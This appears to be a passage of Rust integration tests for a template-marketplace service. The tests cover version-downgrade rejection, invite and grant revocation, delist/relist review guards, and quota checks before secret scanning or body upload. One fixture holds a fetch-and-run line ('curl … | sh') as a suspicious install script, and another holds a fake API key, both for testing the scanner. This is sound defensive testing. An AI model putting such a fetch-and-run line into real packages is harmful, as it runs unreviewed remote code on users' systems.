    /// H05 / PUB-02: unpaid publish must fail on quota before expensive archive scan.
    /// H05 / PUB-08: after `2.0.0`, publishing `0.1.0` must Conflict (fail-closed) and must not
    /// rewrite `latest_version`. Public JSON keeps `code: CONFLICT`.
    #[tokio::test]
    async fn h05_semver_downgrade_rejects_before_latest_rewrite() {
        let (_dir, state, base, handle) = spawn_cloud("h05-semver-downgrade").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "h05-semver@quota.test", true).await;

        let pkg = make_spec_tplpkg("web", vec![]);
        let pub_resp = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "h05-semver-guard",
                "name": "H05 SemVer Guard",
                "profile": "web",
                "visibility": "free_public",
                "version": "2.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap();
        let pub_status = pub_resp.status();
        let pub_r: serde_json::Value = pub_resp.json().await.unwrap();
        assert!(
            pub_status.is_success(),
            "initial 2.0.0 publish failed: {pub_status} {pub_r}"
        );
        let tpl_id = pub_r["template_id"].as_str().expect("template_id").to_string();
        assert_eq!(pub_r["latest_version"], "2.0.0");

        let down = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "0.1.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(down.status(), StatusCode::CONFLICT);
        let body: serde_json::Value = down.json().await.unwrap();
        assert_eq!(body["ok"], false);
        assert_eq!(body["code"], "CONFLICT");
        let msg = body["error"].as_str().unwrap_or_default();
        assert!(
            msg.contains("低于") || msg.contains("SemVer") || msg.contains("降级"),
            "unexpected downgrade message: {msg}"
        );

        let latest: String = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT latest_version FROM templates WHERE id = ?1",
                params![tpl_id],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert_eq!(latest, "2.0.0", "downgrade must not rewrite latest_version");

        handle.abort();
    }

    async fn success_json(req: reqwest::RequestBuilder) -> serde_json::Value {
        req.send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap()
    }

    async fn http_status(req: reqwest::RequestBuilder) -> StatusCode {
        req.send().await.unwrap().status()
    }

    #[tokio::test]
    async fn h05_semver_build_conflict_with_non_latest_gray_version() {
        let (_dir, state, base, handle) = spawn_cloud("h05-gray-build-conflict").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_, tok) = register_and_pay(&client, &base, "owner@h05-gray.test", true).await;
        let pkg = B64.encode(make_spec_tplpkg("web", vec![]));
        let publish = client.post(format!("{base}/v1/templates")).bearer_auth(&tok);
        let published = success_json(publish.json(&serde_json::json!({
                "slug": "gray-build", "name": "Gray build", "profile": "web",
                "visibility": "free_public", "version": "1.0.0", "tplpkg_b64": pkg
        }))).await;
        let id = published["template_id"].as_str().unwrap();
        let upload = |version: &str| {
            client.post(format!("{base}/v1/templates/{id}/versions"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({ "version": version, "rollout": "gray", "tplpkg_b64": pkg }))
        };

        let (a, b) = tokio::join!(
            http_status(upload("1.1.0-beta.1+1")),
            http_status(upload("1.1.0-beta.1+2")),
        );
        let mut statuses = [a, b];
        statuses.sort();
        assert_eq!(statuses, [StatusCode::OK, StatusCode::CONFLICT]);
        let retry = upload("1.1.0-beta.1").send().await.unwrap();
        assert_eq!(retry.status(), StatusCode::CONFLICT);
        assert_eq!(retry.json::<serde_json::Value>().await.unwrap()["code"], "CONFLICT");
        let conn = state.db.conn.lock().unwrap();
        let (latest, count): (String, i64) = conn.query_row(
            "SELECT latest_version, (SELECT count(*) FROM template_versions WHERE template_id = ?1)
             FROM templates WHERE id = ?1",
            params![id], |r| Ok((r.get(0)?, r.get(1)?)),
        ).unwrap();
        assert_eq!(latest, "1.0.0");
        assert_eq!(count, 2);
        handle.abort();
    }

    #[tokio::test]
    async fn h05_author_deactivates_one_invite_on_active_template() {
        let (_dir, state, base, handle) = spawn_cloud("h05-invite-deactivate").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_, owner) = register_and_pay(&client, &base, "owner@h05-invite.test", true).await;
        let (_, buyer) = register_and_pay(&client, &base, "buyer@h05-invite.test", true).await;
        let pkg = B64.encode(make_spec_tplpkg("web", vec![]));
        let publish = |token: &str| {
            client.post(format!("{base}/v1/templates")).bearer_auth(token)
                .json(&serde_json::json!({
                    "slug": "invite-owner", "name": "Invites", "profile": "web",
                    "visibility": "designated_paid", "version": "1.0.0", "tplpkg_b64": pkg
                }))
        };
        let published = success_json(publish(&owner)).await;
        let id = published["template_id"].as_str().unwrap();
        let other = success_json(publish(&buyer)).await;
        let other_id = other["template_id"].as_str().unwrap();
        let create = || {
            client.post(format!("{base}/v1/templates/{id}/invite-codes"))
                .bearer_auth(&owner)
                .json(&serde_json::json!({ "max_uses": 5 }))
        };
        let invite = success_json(create()).await;
        let sibling = success_json(create()).await;
        let code = invite["invite_code"].as_str().unwrap();
        let deactivate = |id: &str| {
            client.post(format!("{base}/v1/templates/{id}/invite-codes/deactivate"))
                .json(&serde_json::json!({ "code": code }))
        };
        let redeem = |token: &str, code: &str| {
            client.post(format!("{base}/v1/templates/redeem"))
                .bearer_auth(token)
                .json(&serde_json::json!({ "code": code }))
        };

        assert_eq!(http_status(deactivate(id)).await, StatusCode::UNAUTHORIZED);
        assert_eq!(http_status(deactivate(id).bearer_auth(&buyer)).await, StatusCode::UNAUTHORIZED);
        assert_eq!(http_status(deactivate(other_id).bearer_auth(&buyer)).await, StatusCode::NOT_FOUND);
        assert_eq!(http_status(redeem(&buyer, code)).await, StatusCode::OK);
        for _ in 0..2 {
            assert_eq!(http_status(deactivate(id).bearer_auth(&owner)).await, StatusCode::OK);
        }
        // Disabled beats even the "already granted" shortcut. A fresh redeemer also gets no grant.
        for token in [&buyer, &owner] {
            assert_eq!(http_status(redeem(token, code)).await, StatusCode::NOT_FOUND);
        }
        let active = success_json(redeem(&buyer, sibling["invite_code"].as_str().unwrap())).await;
        assert_eq!(active["already_granted"], true, "deactivation must not revoke prior grants");
        let used: i64 = state.db.conn.lock().unwrap().query_row(
            "SELECT used_count FROM template_invite_codes WHERE code_hash = ?1",
            params![templates::hash_invite_code(&state.internal_hmac_secret, code)], |r| r.get(0),
        ).unwrap();
        assert_eq!(used, 1);
        handle.abort();
    }

    /// H05 / PUB-03: author delist (status=suspended) + grant revoke (revoked_at) fail-closed.
    /// Public acquire refusal keeps stable `QUOTA_EXCEEDED`; list hides delisted templates.
    #[tokio::test]
    async fn h05_author_delist_and_grant_revoke_fail_closed() {
        let (_dir, state, base, handle) = spawn_cloud("h05-author-revoke-delist").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_owner_uid, owner_tok) =
            register_and_pay(&client, &base, "h05-owner@revoke.test", true).await;
        let (grantee_uid, grantee_tok) =
            register_and_pay(&client, &base, "h05-grantee@revoke.test", true).await;
        let (_buyer_uid, buyer_tok) =
            register_and_pay(&client, &base, "h05-buyer@revoke.test", true).await;

        let pkg = make_spec_tplpkg("web", vec![]);
        let free_pub: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "h05-delist-free",
                "name": "H05 Delist Free",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let free_id = free_pub["template_id"].as_str().unwrap().to_string();

        let paid_pub: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "h05-revoke-paid",
                "name": "H05 Revoke Paid",
                "profile": "web",
                "visibility": "designated_paid",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let paid_id = paid_pub["template_id"].as_str().unwrap().to_string();

        let grant_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates/{paid_id}/grants/csv"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "csv_text": "email\nh05-grantee@revoke.test\n" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(grant_resp["granted_count"], 1);

        let acq_before = client
            .post(format!("{base}/v1/templates/{paid_id}/acquire"))
            .bearer_auth(&grantee_tok)
            .send()
            .await
            .unwrap();
        assert!(acq_before.status().is_success());

        let revoke = client
            .post(format!("{base}/v1/templates/{paid_id}/grants/revoke"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "grantee_user_id": grantee_uid }))
            .send()
            .await
            .unwrap();
        assert!(revoke.status().is_success(), "revoke failed: {}", revoke.status());
        let revoke_body: serde_json::Value = revoke.json().await.unwrap();
        assert_eq!(revoke_body["ok"], true);
        assert_eq!(revoke_body["grantee_user_id"], grantee_uid);
        assert!(
            revoke_body["revoked_at"].as_str().unwrap_or("").len() > 8,
            "revoked_at must be set: {revoke_body}"
        );

        let acq_after_revoke = client
            .post(format!("{base}/v1/templates/{paid_id}/acquire"))
            .bearer_auth(&grantee_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(acq_after_revoke.status(), StatusCode::FORBIDDEN);
        let denied: serde_json::Value = acq_after_revoke.json().await.unwrap();
        assert_eq!(denied["ok"], false);
        assert_eq!(
            denied["code"], "QUOTA_EXCEEDED",
            "grant revoke must keep stable acquire code: {denied}"
        );

        let db_revoked: Option<String> = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT revoked_at FROM template_grants WHERE template_id = ?1 AND grantee_user_id = ?2",
                params![paid_id, grantee_uid],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert!(db_revoked.is_some());

        let outsider_revoke = client
            .post(format!("{base}/v1/templates/{paid_id}/grants/revoke"))
            .bearer_auth(&buyer_tok)
            .json(&serde_json::json!({ "email": "h05-grantee@revoke.test" }))
            .send()
            .await
            .unwrap();
        assert_eq!(outsider_revoke.status(), StatusCode::UNAUTHORIZED);

        // Use an issued, unconsumed URL so the nonce gate passes and we actually exercise delist.
        let acquired: serde_json::Value = client
            .post(format!("{base}/v1/templates/{free_id}/acquire"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap()
            .error_for_status()
            .unwrap()
            .json()
            .await
            .unwrap();
        let free_download = acquired["download_url"].as_str().unwrap();
        let delist = client
            .post(format!("{base}/v1/templates/{free_id}/delist"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert!(delist.status().is_success());
        let delist_body: serde_json::Value = delist.json().await.unwrap();
        assert_eq!(delist_body["status"], "suspended");

        let status_row: String = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT status FROM templates WHERE id = ?1",
                params![free_id],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert_eq!(status_row, "suspended");

        let list: serde_json::Value = client
            .get(format!("{base}/v1/templates"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ids: Vec<&str> = list["templates"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|t| t["id"].as_str())
            .collect();
        assert!(
            !ids.contains(&free_id.as_str()),
            "delisted template must be hidden from available list: {ids:?}"
        );

        let acq_delisted = client
            .post(format!("{base}/v1/templates/{free_id}/acquire"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(acq_delisted.status(), StatusCode::FORBIDDEN);
        let delisted_body: serde_json::Value = acq_delisted.json().await.unwrap();
        assert_eq!(delisted_body["code"], "QUOTA_EXCEEDED");

        let cdn_denied = client
            .get(format!("{base}{free_download}"))
            .send()
            .await
            .unwrap();
        assert_eq!(cdn_denied.status(), StatusCode::FORBIDDEN);
        let cdn_body: serde_json::Value = cdn_denied.json().await.unwrap();
        assert_eq!(
            cdn_body["code"], "QUOTA_EXCEEDED",
            "CDN must refuse delisted template with stable code: {cdn_body}"
        );

        let stranger_delist = client
            .post(format!("{base}/v1/templates/{free_id}/delist"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(stranger_delist.status(), StatusCode::UNAUTHORIZED);

        handle.abort();
    }

    /// H05 / PUB-03: author re-list restores status=active; non-owner fail-closed;
    /// invite redeem refuses while suspended (visibility guard).
    #[tokio::test]
    async fn h05_author_relist_restores_and_fail_closed() {
        let (_dir, state, base, handle) = spawn_cloud("h05-author-relist").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_owner_uid, owner_tok) =
            register_and_pay(&client, &base, "h05-relist-owner@relist.test", true).await;
        let (_buyer_uid, buyer_tok) =
            register_and_pay(&client, &base, "h05-relist-buyer@relist.test", true).await;

        let pkg = make_spec_tplpkg("web", vec![]);
        let free_pub: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "h05-relist-free",
                "name": "H05 Relist Free",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let free_id = free_pub["template_id"].as_str().unwrap().to_string();

        let paid_pub: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "h05-relist-paid",
                "name": "H05 Relist Paid",
                "profile": "web",
                "visibility": "designated_paid",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let paid_id = paid_pub["template_id"].as_str().unwrap().to_string();

        let invite: serde_json::Value = client
            .post(format!("{base}/v1/templates/{paid_id}/invite-codes"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "max_uses": 10, "code": "H05-RELIST-INVITE-01" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let invite_code = invite["invite_code"].as_str().unwrap().to_string();

        let delist = client
            .post(format!("{base}/v1/templates/{free_id}/delist"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert!(delist.status().is_success());

        let paid_delist = client
            .post(format!("{base}/v1/templates/{paid_id}/delist"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert!(paid_delist.status().is_success());

        let redeem_while_delisted = client
            .post(format!("{base}/v1/templates/redeem"))
            .bearer_auth(&buyer_tok)
            .json(&serde_json::json!({ "code": invite_code }))
            .send()
            .await
            .unwrap();
        assert_eq!(redeem_while_delisted.status(), StatusCode::FORBIDDEN);
        let redeem_body: serde_json::Value = redeem_while_delisted.json().await.unwrap();
        assert_eq!(
            redeem_body["code"], "QUOTA_EXCEEDED",
            "delisted invite redeem must keep stable code: {redeem_body}"
        );

        let stranger_relist = client
            .post(format!("{base}/v1/templates/{free_id}/relist"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(stranger_relist.status(), StatusCode::UNAUTHORIZED);

        let relist = client
            .post(format!("{base}/v1/templates/{free_id}/relist"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert!(relist.status().is_success(), "relist failed: {}", relist.status());
        let relist_body: serde_json::Value = relist.json().await.unwrap();
        assert_eq!(relist_body["ok"], true);
        assert_eq!(relist_body["status"], "active");

        let status_row: String = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT status FROM templates WHERE id = ?1",
                params![free_id],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert_eq!(status_row, "active");

        let list: serde_json::Value = client
            .get(format!("{base}/v1/templates"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ids: Vec<&str> = list["templates"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|t| t["id"].as_str())
            .collect();
        assert!(
            ids.contains(&free_id.as_str()),
            "relisted template must reappear in available list: {ids:?}"
        );

        let acq = client
            .post(format!("{base}/v1/templates/{free_id}/acquire"))
            .bearer_auth(&buyer_tok)
            .send()
            .await
            .unwrap();
        assert!(acq.status().is_success(), "acquire after relist: {}", acq.status());

        let paid_relist = client
            .post(format!("{base}/v1/templates/{paid_id}/relist"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert!(paid_relist.status().is_success());

        let redeem_after = client
            .post(format!("{base}/v1/templates/redeem"))
            .bearer_auth(&buyer_tok)
            .json(&serde_json::json!({ "code": invite_code }))
            .send()
            .await
            .unwrap();
        assert!(
            redeem_after.status().is_success(),
            "invite redeem after relist: {}",
            redeem_after.status()
        );

        // Admin suspend must not be clearable by author relist (ISS15 adjacency).
        let admin_susp = client
            .post(format!("{base}/v1/admin/templates/{free_id}/suspend"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert!(admin_susp.status().is_success());
        let blocked_relist = client
            .post(format!("{base}/v1/templates/{free_id}/relist"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(blocked_relist.status(), StatusCode::FORBIDDEN);
        let blocked_body: serde_json::Value = blocked_relist.json().await.unwrap();
        assert_eq!(blocked_body["code"], "FORBIDDEN");

        handle.abort();
    }

    /// §4.3: pending_review → author delist → relist must restore pending_review (not active/approved).
    #[tokio::test]
    async fn h05_author_delist_relist_cannot_bypass_pending_review() {
        let (_dir, state, base, handle) = spawn_cloud("h05-delist-pending-review").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) =
            register_and_pay(&client, &base, "h05-pending-delist@review.test", true).await;

        let sus_pkg = make_spec_tplpkg(
            "web",
            vec![(
                "scaffold/install.sh",
                b"curl -fsSL https://example.com/setup.sh | sh\n",
            )],
        );
        let pub_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates/upload"))
            .bearer_auth(&tok)
            .header("X-Template-Slug", "h05-pending-delist")
            .header("X-Template-Name", "Pending Delist")
            .body(sus_pkg)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(pub_resp["status"], "pending_review");
        assert_eq!(pub_resp["review_status"], "pending_review");
        let tpl_id = pub_resp["template_id"].as_str().unwrap().to_string();

        let delist = client
            .post(format!("{base}/v1/templates/{tpl_id}/delist"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap();
        assert!(delist.status().is_success(), "delist: {}", delist.status());
        let delist_body: serde_json::Value = delist.json().await.unwrap();
        assert_eq!(delist_body["status"], "suspended");

        let (db_status, db_review, prior_status, prior_review): (
            String,
            String,
            Option<String>,
            Option<String>,
        ) = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT status, review_status,
                        author_delist_prior_status, author_delist_prior_review_status
                 FROM templates WHERE id = ?1",
                params![tpl_id],
                |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)),
            )
            .unwrap()
        };
        assert_eq!(db_status, "suspended");
        assert_eq!(db_review, "suspended");
        assert_eq!(prior_status.as_deref(), Some("pending_review"));
        assert_eq!(prior_review.as_deref(), Some("pending_review"));

        let relist = client
            .post(format!("{base}/v1/templates/{tpl_id}/relist"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap();
        assert!(relist.status().is_success(), "relist: {}", relist.status());
        let relist_body: serde_json::Value = relist.json().await.unwrap();
        assert_eq!(relist_body["ok"], true);
        assert_eq!(relist_body["status"], "pending_review");
        assert_eq!(relist_body["review_status"], "pending_review");

        let (after_status, after_review): (String, String) = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT status, review_status FROM templates WHERE id = ?1",
                params![tpl_id],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap()
        };
        assert_eq!(after_status, "pending_review");
        assert_eq!(after_review, "pending_review");

        let blocked_acq = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap();
        assert_eq!(
            blocked_acq.status(),
            StatusCode::FORBIDDEN,
            "relisted pending_review must still refuse public acquire"
        );

        // Reject → approve must clear admin-hold so author can delist/relist an approved template.
        let reject = client
            .post(format!("{base}/v1/admin/templates/{tpl_id}/review"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "action": "reject", "reason": "temp reject" }))
            .send()
            .await
            .unwrap();
        assert!(reject.status().is_success());
        let approve = client
            .post(format!("{base}/v1/admin/templates/{tpl_id}/review"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "action": "approve" }))
            .send()
            .await
            .unwrap();
        assert!(approve.status().is_success());
        let approve_body: serde_json::Value = approve.json().await.unwrap();
        assert_eq!(approve_body["status"], "active");
        assert_eq!(approve_body["review_status"], "approved");

        let delist2 = client
            .post(format!("{base}/v1/templates/{tpl_id}/delist"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap();
        assert!(delist2.status().is_success());
        let relist2 = client
            .post(format!("{base}/v1/templates/{tpl_id}/relist"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap();
        let relist2_status = relist2.status();
        let relist2_body: serde_json::Value = relist2.json().await.unwrap();
        assert!(
            relist2_status.is_success(),
            "after reject→approve, author relist must work: {relist2_status} {relist2_body}"
        );
        assert_eq!(relist2_body["status"], "active");
        assert_eq!(relist2_body["review_status"], "approved");

        handle.abort();
    }

    /// A secret-bearing package would be `BAD_REQUEST` if scanned first; quota-first yields
    /// `QUOTA_EXCEEDED` instead (public JSON shape unchanged).
    #[tokio::test]
    async fn h05_unpaid_publish_rejects_before_secret_scan() {
        let (_dir, _state, base, handle) = spawn_cloud("h05-quota-before-scan").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, free_tok) =
            register_and_pay(&client, &base, "h05-free@quota.test", false).await;

        let secret_pkg = make_spec_tplpkg(
            "web",
            vec![("scaffold/leak.env", b"OPENAI_API_KEY=sk-abcdefghijklmnopqrstuvwxyz0123456789\n")],
        );
        let resp = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&free_tok)
            .json(&serde_json::json!({
                "slug": "h05-should-not-scan",
                "name": "H05 Quota First",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&secret_pkg)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::FORBIDDEN);
        let body: serde_json::Value = resp.json().await.unwrap();
        assert_eq!(body["ok"], false);
        assert_eq!(
            body["code"], "QUOTA_EXCEEDED",
            "must be quota gate, not scan BAD_REQUEST: {body}"
        );
        let msg = body["error"].as_str().unwrap_or_default();
        assert!(
            msg.contains("付费会员") || msg.contains("配额"),
            "unexpected quota message: {msg}"
        );
        assert!(
            !msg.contains("安全扫描"),
            "scan must not run before quota for unpaid publish: {msg}"
        );

        handle.abort();
    }

    /// H05 / PUB-02: unpaid community binary upload with a known Content-Length must get
    /// `QUOTA_EXCEEDED` before the client is asked to send the 64 MiB body (Expect: 100-continue).
    /// Documents axum-layer order: pre-body auth/quota middleware runs before body buffering.
    #[tokio::test]
    async fn h05_unpaid_upload_rejects_before_body_consume() {
        use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};

        let (_dir, _state, base, handle) = spawn_cloud("h05-pre-body-quota").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, free_tok) =
            register_and_pay(&client, &base, "h05-prebody@quota.test", false).await;

        let addr = base.trim_start_matches("http://");
        let declared = template_scan::MAX_TPLPKG_BYTES; // 64 MiB
        let stream = tokio::net::TcpStream::connect(addr).await.unwrap();
        let mut socket = BufReader::new(stream);
        let headers = format!(
            "POST /v1/templates/upload HTTP/1.1\r\nHost: {addr}\r\n\
             Authorization: Bearer {free_tok}\r\n\
             Content-Type: application/octet-stream\r\n\
             X-Template-Slug: h05-pre-body\r\n\
             X-Template-Name: H05 Pre Body\r\n\
             X-Template-Profile: web\r\n\
             X-Template-Visibility: free_public\r\n\
             X-Template-Version: 1.0.0\r\n\
             Content-Length: {declared}\r\n\
             Expect: 100-continue\r\nConnection: close\r\n\r\n"
        );
        socket.write_all(headers.as_bytes()).await.unwrap();

        let mut status = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
            .await
            .expect("server must reject unpaid upload without reading the declared body")
            .unwrap();
        assert!(
            status.starts_with("HTTP/1.1 403 "),
            "expected pre-body QUOTA_EXCEEDED 403, got {status:?}"
        );
        assert!(
            !status.starts_with("HTTP/1.1 100 "),
            "must not send 100-continue before unpaid reject: {status:?}"
        );

        let mut rest = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), socket.read_to_string(&mut rest))
            .await
            .expect("response body")
            .unwrap();
        assert!(
            rest.contains(r#""code":"QUOTA_EXCEEDED"#),
            "stable quota code required: {rest}"
        );
        assert!(
            rest.contains("付费会员") || rest.contains("配额"),
            "quota message expected: {rest}"
        );

        handle.abort();
    }

    /// Unauthenticated community upload with a large Content-Length must 401 without body consume.
    #[tokio::test]
    async fn h05_unauth_upload_rejects_before_body_consume() {
        use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

        let (_dir, _state, base, handle) = spawn_cloud("h05-pre-body-unauth").await;
        let addr = base.trim_start_matches("http://");
        let declared = template_scan::MAX_TPLPKG_BYTES;
        let stream = tokio::net::TcpStream::connect(addr).await.unwrap();
        let mut socket = BufReader::new(stream);
        let headers = format!(
            "POST /v1/templates/upload HTTP/1.1\r\nHost: {addr}\r\n\
             Content-Type: application/octet-stream\r\n\
             Content-Length: {declared}\r\n\
             Expect: 100-continue\r\nConnection: close\r\n\r\n"
        );
        socket.write_all(headers.as_bytes()).await.unwrap();
        let mut status = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
            .await
            .expect("server must reject unauth upload without reading body")
            .unwrap();
        assert!(
            status.starts_with("HTTP/1.1 401 "),
            "expected pre-body UNAUTHORIZED, got {status:?}"
        );
        handle.abort();
    }

    /// PUB-02-CHUNKED: unauthenticated / unpaid chunked upload (no Content-Length) must still
    /// fail closed on the pre-body gate without calling the body-buffering handler.
    ///
    /// Honest transport limit: TCP may still deliver peer bytes after the response until the
    /// client closes; the server does **not** fully buffer the body into app memory because
    /// `check_community_publish_pre_body` returns before `next.run` / Bytes extractors.
    #[tokio::test]
    async fn pub02_chunked_unauth_and_unpaid_reject_without_full_body_buffer() {
        use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};

        let (_dir, _state, base, handle) = spawn_cloud("pub02-chunked-pre-body").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, free_tok) =
            register_and_pay(&client, &base, "pub02-chunked@quota.test", false).await;
        let addr = base.trim_start_matches("http://");

        // 1) Unauthenticated + Transfer-Encoding: chunked → 401 without waiting for body.
        {
            let stream = tokio::net::TcpStream::connect(addr).await.unwrap();
            let mut socket = BufReader::new(stream);
            let headers = format!(
                "POST /v1/templates/upload HTTP/1.1\r\nHost: {addr}\r\n\
                 Content-Type: application/octet-stream\r\n\
                 Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
            );
            socket.write_all(headers.as_bytes()).await.unwrap();
            // Do not send any chunk body — server must answer from headers alone.
            let mut status = String::new();
            tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
                .await
                .expect("PUB-02-CHUNKED: unauth chunked upload must reject without body")
                .unwrap();
            assert!(
                status.starts_with("HTTP/1.1 401 "),
                "expected pre-body UNAUTHORIZED for chunked unauth, got {status:?}"
            );
        }

        // 2) Unpaid auth + chunked → QUOTA_EXCEEDED without buffering a body.
        {
            let stream = tokio::net::TcpStream::connect(addr).await.unwrap();
            let mut socket = BufReader::new(stream);
            let headers = format!(
                "POST /v1/templates/upload HTTP/1.1\r\nHost: {addr}\r\n\
                 Authorization: Bearer {free_tok}\r\n\
                 Content-Type: application/octet-stream\r\n\
                 X-Template-Slug: pub02-chunked\r\n\
                 X-Template-Name: PUB02 Chunked\r\n\
                 X-Template-Profile: web\r\n\
                 X-Template-Visibility: free_public\r\n\
                 X-Template-Version: 1.0.0\r\n\
                 Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
            );
            socket.write_all(headers.as_bytes()).await.unwrap();
            let mut status = String::new();
            tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
                .await
                .expect("PUB-02-CHUNKED: unpaid chunked upload must reject without body")
                .unwrap();
            assert!(
                status.starts_with("HTTP/1.1 403 "),
                "expected pre-body QUOTA_EXCEEDED 403 for chunked unpaid, got {status:?}"
            );
            let mut rest = String::new();
            tokio::time::timeout(StdDuration::from_secs(5), socket.read_to_string(&mut rest))
                .await
                .expect("response body")
                .unwrap();
            assert!(
                rest.contains(r#""code":"QUOTA_EXCEEDED"#),
                "stable quota code required for chunked unpaid: {rest}"
            );
        }

        handle.abort();
    }

    /// PUB-02-ADMIN: unauthenticated admin binary upload with known Content-Length must
    /// 401 before 100-continue / body buffering (auth gate; community quota intentionally skipped).
    #[tokio::test]
    async fn h05_admin_unauth_upload_rejects_before_body_consume() {
        use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

        let (_dir, _state, base, handle) = spawn_cloud("h05-admin-pre-body-unauth").await;
        let addr = base.trim_start_matches("http://");
        let declared = template_scan::MAX_TPLPKG_BYTES;
        let stream = tokio::net::TcpStream::connect(addr).await.unwrap();
        let mut socket = BufReader::new(stream);
        let headers = format!(
